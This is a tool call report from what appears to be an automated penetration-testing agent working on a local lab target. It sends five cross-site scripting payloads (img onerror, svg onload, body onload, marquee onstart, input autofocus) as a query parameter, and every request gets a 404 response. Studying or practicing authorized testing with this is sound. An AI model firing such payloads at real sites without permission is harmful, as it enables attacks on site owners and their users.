# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: retry_alternative_xss_vectors_
- **Call ID**: 3EL4q7SN4olgQLgsFsNPkh6QQEv

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32787/page
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    ?name=<marquee/onstart=alert('XSS')>
    ?name=<body/onload=alert('XSS')>
    ?name=<img/src=x/onerror=alert('XSS')>
    ?name=<svg/onload=alert('XSS')>
    ?name=<input/onfocus=alert('XSS')/autofocus>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] ?name=<img/src=x/onerror=alert('XSS')> -> Status: 404, Size: 232 bytes
[info] [1/5] ?name=<marquee/onstart=alert('XSS')> -> Status: 404, Size: 232 bytes
[info] [5/5] ?name=<input/onfocus=alert('XSS')/autofocus> -> Status: 404, Size: 232 bytes
[info] [4/5] ?name=<svg/onload=alert('XSS')> -> Status: 404, Size: 232 bytes
[info] [2/5] ?name=<body/onload=alert('XSS')> -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3231690112.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: ?name=<img/src=x/onerror=alert('XSS')>
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:05:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #1 ---
Path: ?name=<marquee/onstart=alert('XSS')>
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:05:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #5 ---
Path: ?name=<input/onfocus=alert('XSS')/autofocus>
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:05:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: ?name=<svg/onload=alert('XSS')>
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:05:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: ?name=<body/onload=alert('XSS')>
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:05:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      ?name=<img/src=x/onerror=alert('XSS')>             404      232       
[info] 1      ?name=<marquee/onstart=alert('XSS')>               404      232       
[info] 5      ?name=<input/onfocus=alert('XSS')/autofocus>       404      232       
[info] 4      ?name=<svg/onload=alert('XSS')>                    404      232       
[info] 2      ?name=<body/onload=alert('XSS')>                   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
